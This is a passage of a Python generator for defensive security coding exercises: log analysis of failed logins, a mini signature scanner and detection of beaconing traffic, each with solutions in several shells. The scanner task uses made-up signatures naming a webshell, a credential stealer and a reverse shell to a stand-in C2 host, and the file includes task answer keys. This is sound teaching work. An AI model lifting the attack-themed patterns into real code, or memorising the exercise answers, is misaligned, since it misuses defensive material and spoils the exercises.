           "echo \"$ips\" | sort | uniq -c | sort -rn | head -3 | awk '{print \"  \" $2, $1}'\necho \"Successful logins from attacker IPs:\"\n"
           "hits=$(echo \"$ips\" | awk 'NR==FNR {a[$1]=1; next} /Accepted/ {for (i=1; i<NF; i++) { if ($i==\"for\") u=$(i+1); if ($i==\"from\") ip=$(i+1) }\n"
           "  if (ip in a) print \"  \" ip, u}' - auth.log)\nif [[ -n \"$hits\" ]]; then echo \"$hits\"; else echo \"  none\"; fi"),
     ], "powershell": [
         S("Collect the failure IPs once, then build each section.",
           "$ips = @(Select-String -Path auth.log -Pattern 'Failed password.* from (\\S+) port' | ForEach-Object { $_.Matches[0].Groups[1].Value })\n"
           "$groups = $ips | Group-Object | Sort-Object Count -Descending\n\"Failed logins: $($ips.Count)\"\n\"Attacker IPs: $(@($groups).Count)\"\n\"Top 3:\"\n"
           "$groups | Select-Object -First 3 | ForEach-Object { \"  $($_.Name) $($_.Count)\" }"),
         S("Successes: match Accepted lines, keep those whose IP is in the attacker list (-contains).",
           "$ips = @(Select-String -Path auth.log -Pattern 'Failed password.* from (\\S+) port' | ForEach-Object { $_.Matches[0].Groups[1].Value })\n"
           "$groups = $ips | Group-Object | Sort-Object Count -Descending\n\"Failed logins: $($ips.Count)\"\n\"Attacker IPs: $(@($groups).Count)\"\n\"Top 3:\"\n"
           "$groups | Select-Object -First 3 | ForEach-Object { \"  $($_.Name) $($_.Count)\" }\n\"Successful logins from attacker IPs:\"\n"
           "$hits = @(Select-String -Path auth.log -Pattern 'Accepted \\S+ for (\\S+) from (\\S+) port' | ForEach-Object {\n"
           "    $u = $_.Matches[0].Groups[1].Value; $ip = $_.Matches[0].Groups[2].Value\n    if ($ips -contains $ip) { \"  $ip $u\" }\n})\n"
           "if ($hits.Count) { $hits } else { '  none' }"),
     ]},
     why="Automating the summary means every incident report has the same facts in the same place - and you never miscount at 3 a.m.")

# Made-up training signatures - realistic shape ($ ( : /) but NOT real malware strings, so real antivirus leaves the files alone.
SIGS = [("webshell", "run_cmd($_REQ"), ("stealer", "vault::dumpcreds"), ("testsig", "SS-TRAINING-SIGNATURE-0001"),
        ("revshell", "tcp://c2.lab.invalid/"), ("macro", "Sub AutoRun_Payload()")]
FILLER = ["Quarterly numbers attached.", "Meeting moved to 3pm.", "function render(){ return 1; }", "SELECT name FROM parts;",
          "Please approve the purchase order.", "<html><body>ok</body></html>"]


def _scan(rng, p):
    files, exp = {}, []
    names = rng.sample(["inv0412.txt", "notes.txt", "upload1.php", "report.docm", "run.sh", "readme.txt", "cache2.php", "tools.ps1", "img7.svg"], rng.randint(6, 9))
    for nm in sorted(names):
        body = [rng.choice(FILLER) for _ in range(rng.randint(3, 10))]
        hit = [s for s in SIGS if rng.random() < 0.18]
        for s in hit:
            body.insert(rng.randrange(len(body) + 1), f"x {s[1]} y")
        files[f"files/{nm}"] = D.text(body)
        exp += [f"{nm} {s[0]}" for s in SIGS if s in hit]
    files["signatures.txt"] = D.text(f"{a}|{b}" for a, b in SIGS)
    if not exp:
        return _scan(rng, p)
    return files, D.text(exp)


task("sig_scan", 9, "Signature scanner", "Files & folders", ["load rules from a file", "scan every file", "literal (not regex) matching"],
     """Build a mini antivirus. signatures.txt lines are  NAME|TEXT . Scan every file in files/ and print  FILENAME NAME  for
each signature whose TEXT appears in the file (exact, case-sensitive, NOT a regex - some contain $ ( : and /).
Order: by filename A-Z, then in the order of signatures.txt.""",
     _scan,
     {"python": [
         S("Load the signatures: split('|', 1) gives [name, text].",
           'with open("signatures.txt") as f:\n    sigs = [line.rstrip("\\n").split("|", 1) for line in f if line.strip()]\nprint(sigs)'),
         S("For every file (sorted), read it and test each signature with 'in' (plain text, so $ and ( are fine).",
           'import os\n\nwith open("signatures.txt") as f:\n    sigs = [line.rstrip("\\n").split("|", 1) for line in f if line.strip()]\n'
           'for name in sorted(os.listdir("files")):\n    with open(os.path.join("files", name)) as f:\n        body = f.read()\n'
           '    for sig, text in sigs:\n        if text in body:\n            print(name, sig)'),
     ], "bash": [
         S("Loop over files, and for each over the signatures. grep -F = fixed string (no regex); -q = quiet, just success/fail.",
           'for f in files/*; do\n  while IFS="|" read -r sig text; do\n    if grep -qF -- "$text" "$f"; then echo "$(basename "$f") $sig"; fi\n'
           '  done < signatures.txt\ndone'),
     ], "powershell": [
         S("-SimpleMatch makes Select-String literal; -CaseSensitive for exact; -Quiet returns True/False.",
           "$sigs = Get-Content signatures.txt | Where-Object { $_ } | ForEach-Object { ,($_ -split '\\|', 2) }\n"
           "Get-ChildItem files -File | Sort-Object Name | ForEach-Object {\n    $file = $_\n    foreach ($s in $sigs) {\n"
           "        if (Select-String -Path $file.FullName -Pattern $s[1] -SimpleMatch -CaseSensitive -Quiet) { \"$($file.Name) $($s[0])\" }\n    }\n}"),
     ]},
     why="This is how YARA-style and AV signature scanning works at heart: known-bad patterns tested against every file.",
     bugs={"bash": ('for f in files/*; do\n  while IFS="|" read -r sig text; do\n    if grep -qE -- "$text" "$f"; then echo "$(basename "$f") $sig"; fi\n'
                    '  done < signatures.txt\ndone\n',
                    "-E treats the text as a REGEX, where ( and $ have special meanings - so run_cmd($_REQ is broken. Use -F (fixed string).")})

# ================================================================== LEVEL 10
def _beacon(rng, p):
    k = int(p["K"])
    rows, exp, t0 = [], [], 1767225600 + rng.randint(0, 9_000_000)
    hosts = [f"10.20.1.{x}" for x in rng.sample(range(100, 140), 6)]
    pairs = []
    for b in range(rng.randint(1, 3)):
        src, dst, gap = rng.choice(hosts), D.public_ip(rng), rng.choice([30, 60, 120, 300])
        t = t0 + rng.randint(0, 500)
        n = rng.randint(k, k + 8)
        for _ in range(n):
            rows.append((t, src, dst, 443))
            t += gap + rng.randint(-1, 1)
        pairs.append((src, dst))
    for _ in range(rng.randint(40, 80)):                 # normal browsing: irregular
        rows.append((t0 + rng.randint(0, 6000), rng.choice(hosts), rng.choice(["142.250.72.4", "52.96.165.18", "140.82.112.6", D.public_ip(rng)]), rng.choice([443, 80])))
    for _ in range(3):                                   # a near-miss: regular but too few
        src, dst = rng.choice(hosts), D.public_ip(rng)
        for i in range(k - 2):
            rows.append((t0 + 7000 + i * 60, src, dst, 443))
    rows.sort()
    first = {}
    times = defaultdict(list)
    for t, s, d, _ in rows:
        times[(s, d)].append(t)
        first.setdefault((s, d), t)
    for key in sorted(times, key=lambda x: first[x]):
        ts = times[key]
        if len(ts) < k:
            continue
        gaps = [b - a for a, b in zip(ts, ts[1:])]
        if max(gaps) - min(gaps) <= 2:
            exp.append(f"{key[0]} {key[1]} {min(gaps)}")
    return {"conn.log": D.text(f"{t} {s} {d} {pt}" for t, s, d, pt in rows)}, D.text(exp)


task("beacon", 10, "Find the beacons", "Detection logic", ["group by pair", "gaps between events", "regularity test"],
     """conn.log lines are  EPOCH SRC DST PORT  in time order. Malware 'beacons': it calls home at a steady interval.
For each (SRC, DST) pair with at least «K» connections, compute the gaps between consecutive connections. It's a beacon if
(largest gap - smallest gap) is at most 2 seconds. Print  SRC DST SMALLEST_GAP  for each beacon, ordered by the pair's
first connection.""",
     _beacon,
     {"python": [
         S("Group times per (src, dst) pair. A dict keeps the order pairs were first seen.",
           'times = {}\nwith open("conn.log") as f:\n    for line in f:\n        t, src, dst, port = line.split()\n'
           '        times.setdefault((src, dst), []).append(int(t))\nprint(len(times), "pairs")'),
         S("For pairs with at least «K» times, zip(ts, ts[1:]) pairs each time with the next one; the differences are the gaps.",
           'times = {}\nwith open("conn.log") as f:\n    for line in f:\n        t, src, dst, port = line.split()\n'
           '        times.setdefault((src, dst), []).append(int(t))\nfor (src, dst), ts in times.items():\n    if len(ts) >= «K»:\n'
           '        gaps = [b - a for a, b in zip(ts, ts[1:])]\n        if max(gaps) - min(gaps) <= 2:\n            print(src, dst, min(gaps))'),
     ], "bash": [
         S("awk: per pair remember count, last time, min and max gap, and the order pairs appeared.",
           "awk '{ k = $2 \" \" $3\n  if (!(k in n)) { order[++m] = k; n[k] = 0 }\n  if (n[k] > 0) { g = $1 - last[k]\n"
           "    if (n[k] == 1 || g < lo[k]) lo[k] = g\n    if (n[k] == 1 || g > hi[k]) hi[k] = g }\n  n[k]++; last[k] = $1 }\n"
           "END { for (i = 1; i <= m; i++) { k = order[i]; if (n[k] >= «K» && hi[k] - lo[k] <= 2) print k, lo[k] } }' conn.log"),
     ], "powershell": [
         S("An ordered dictionary ([ordered]@{}) keeps first-seen order. Store a list of times per pair, then measure the gaps.",
           "$pairs = [ordered]@{}\nGet-Content conn.log | ForEach-Object {\n    $f = $_ -split ' '\n    $k = \"$($f[1]) $($f[2])\"\n"
           "    if (-not $pairs.Contains($k)) { $pairs[$k] = New-Object System.Collections.Generic.List[long] }\n    $pairs[$k].Add([long]$f[0])\n}\n"
           "foreach ($k in $pairs.Keys) {\n    $ts = $pairs[$k]\n    if ($ts.Count -lt «K») { continue }\n"
           "    $gaps = for ($i = 1; $i -lt $ts.Count; $i++) { $ts[$i] - $ts[$i - 1] }\n    $m = $gaps | Measure-Object -Minimum -Maximum\n"
           "    if ($m.Maximum - $m.Minimum -le 2) { \"$k $($m.Minimum)\" }\n}"),
     ]},
     params=lambda rng: {"K": rng.choice([6, 8, 10])},
     why="Humans browse irregularly. Malware checks in like clockwork - regularity is the tell, even over HTTPS.")
